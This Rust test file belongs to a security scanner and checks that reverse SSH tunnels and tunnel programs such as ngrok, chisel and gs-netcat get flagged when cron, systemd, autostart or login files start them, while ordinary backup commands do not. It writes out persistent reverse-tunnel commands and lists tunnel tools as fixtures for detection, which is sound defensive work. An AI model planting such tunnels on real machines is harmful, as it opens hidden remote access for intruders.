//! A tunnel that a cron job, a unit or a login file starts by itself: `ssh -fNR` back to someone
//! else's computer, or a tunnel program (ngrok, chisel, gs-netcat …), opens the computer to the
//! outside. An ordinary ssh, scp or rsync in a backup job does not. Made-up lines and files.

use scanner::config::Config;
use scanner::modules::common::analyze_command;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::Path;

fn worst(cmd: &str) -> Option<Severity> {
    analyze_command(cmd, &Config::default()).into_iter().map(|i| i.severity).max()
}

fn reasons(cmd: &str) -> Vec<String> {
    analyze_command(cmd, &Config::default()).into_iter().map(|i| i.reason).collect()
}

#[test]
fn a_reverse_ssh_tunnel_is_medium() {
    for cmd in [
        "ssh -fNR 9000:localhost:22 x@203.0.113.5",
        "ssh -R 9000:localhost:22 -N x@203.0.113.5",
        "ssh -N -R9000:localhost:22 x@203.0.113.5",
        "/usr/bin/ssh -i /root/.k -fNR 9000:localhost:22 x@203.0.113.5",
        "ssh -o RemoteForward=9000:localhost:22 -N x@203.0.113.5",
        "ssh -o 'RemoteForward 9000 localhost:22' -N x@203.0.113.5",
        "ssh -oRemoteForward=9000:localhost:22 -N x@203.0.113.5",
        "ssh -N -o remoteforward=9000:localhost:22 x@203.0.113.5",
        "autossh -M 0 -fNR 9000:localhost:22 x@203.0.113.5",
        "/usr/bin/autossh -M 20000 -N -R 9000:localhost:22 x@203.0.113.5",
        "sleep 30; ssh -fNR 9000:localhost:22 x@203.0.113.5",
        "nohup ssh -fNR 9000:localhost:22 x@203.0.113.5 >/dev/null 2>&1 &",
    ] {
        assert_eq!(worst(cmd), Some(Severity::Medium), "{cmd}: {:?}", reasons(cmd));
    }
}

#[test]
fn a_tunnel_program_is_medium() {
    for cmd in [
        "ngrok tcp 22",
        "/opt/ngrok/ngrok tcp 22 --log=stdout",
        "chisel client 203.0.113.5:8080 R:2222:localhost:22",
        "gs-netcat -s secret -l -i",
        "/usr/local/bin/gs-netcat -l -i -s secret",
        "cloudflared tunnel run home",
    ] {
        assert!(worst(cmd) >= Some(Severity::Medium), "{cmd}: {:?}", reasons(cmd));
    }
    assert!(Config::default().tunnel_programs.iter().any(|p| p == "gs-netcat"));
}

#[test]
fn ordinary_ssh_scp_and_rsync_stay_quiet() {
    for cmd in [
        "ssh backup@203.0.113.5 'tar czf - /srv' > /var/backups/srv.tgz",
        "ssh -i /root/.ssh/backup -p 2222 backup@203.0.113.5 uptime",
        "ssh -L 5432:localhost:5432 -N db@203.0.113.5",
        "ssh -o BatchMode=yes -o ConnectTimeout=10 backup@203.0.113.5 true",
        "ssh -F /etc/backup/ssh_config -l backup 203.0.113.5 df",
        "ssh -E /var/log/backup-ssh.log backup@203.0.113.5 df",
        "scp -r /srv backup@203.0.113.5:/backups/",
        "scp -R -r /srv backup@203.0.113.5:/backups/",
        "rsync -az -e 'ssh -p 2222' /srv/ backup@203.0.113.5:/backups/srv/",
        "rsync -aR /srv/./data backup@203.0.113.5:/backups/",
        "echo ssh -fNR is how a reverse tunnel is written",
        "grep -R ngrok /var/log",
    ] {
        assert_eq!(worst(cmd), None, "{cmd}: {:?}", reasons(cmd));
    }
}

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(root: &Path) -> Report {
    write(root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n");
    let opts = ScanOptions { modules: vec![ModuleId::Persistence, ModuleId::DesktopSession], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

fn tunnel_findings(report: &Report) -> Vec<(Severity, String)> {
    report
        .findings
        .iter()
        .filter(|f| format!("{} {} {}", f.title, f.evidence, f.description).contains("tunnel"))
        .map(|f| (f.severity, format!("{} {}", f.rule, f.title)))
        .collect()
}

#[test]
fn a_tunnel_that_starts_by_itself_is_found_where_it_starts() {
    let line = "ssh -fNR 9000:localhost:22 x@203.0.113.5";
    let places: [(&str, String); 5] = [
        ("/etc/cron.d/job", format!("* * * * * root {line}\n")),
        ("/var/spool/cron/crontabs/anna", format!("@reboot {line}\n")),
        ("/etc/systemd/system/job.service", format!("[Service]\nExecStart=/usr/bin/{line}\n")),
        ("/home/anna/.config/autostart/job.desktop", format!("[Desktop Entry]\nType=Application\nExec={line}\n")),
        ("/home/anna/.profile", format!("{line}\n")),
    ];
    for (place, content) in places {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), place, &content);
        let report = scan(dir.path());
        let got = tunnel_findings(&report);
        let all: Vec<_> = report.findings.iter().map(|f| (f.severity, f.rule.clone(), f.evidence.clone())).collect();
        assert!(got.iter().any(|(s, _)| *s >= Severity::Medium), "{place}: {all:?}");
    }
}

#[test]
fn a_packaged_tunnel_program_with_its_packages_own_unit_stays_quiet() {
    use md5::{Digest, Md5};
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let unit = "/usr/lib/systemd/system/cloudflared.service";
    let text = "[Unit]\nDescription=cloudflared\n[Service]\nExecStart=/usr/bin/cloudflared --no-autoupdate tunnel run\n[Install]\nWantedBy=multi-user.target\n";
    write(root, unit, text);
    write(root, "/usr/bin/cloudflared", "\x7fELF cloudflared");
    let sum = |t: &[u8]| Md5::digest(t).iter().map(|b| format!("{b:02x}")).collect::<String>();
    write(root, "/var/lib/dpkg/status", "Package: cloudflared\nStatus: install ok installed\n");
    write(root, "/var/lib/dpkg/info/cloudflared.list", &format!("/usr/bin/cloudflared\n{unit}\n"));
    write(
        root,
        "/var/lib/dpkg/info/cloudflared.md5sums",
        &format!("{}  usr/bin/cloudflared\n{}  {}\n", sum(b"\x7fELF cloudflared"), sum(text.as_bytes()), &unit[1..]),
    );
    let report = scan(root);
    let got: Vec<_> = report
        .findings
        .iter()
        .filter(|f| f.evidence.contains("cloudflared"))
        .map(|f| (f.severity, f.rule.clone()))
        .collect();
    assert!(got.iter().all(|(s, _)| *s < Severity::Medium), "{got:?}");
}
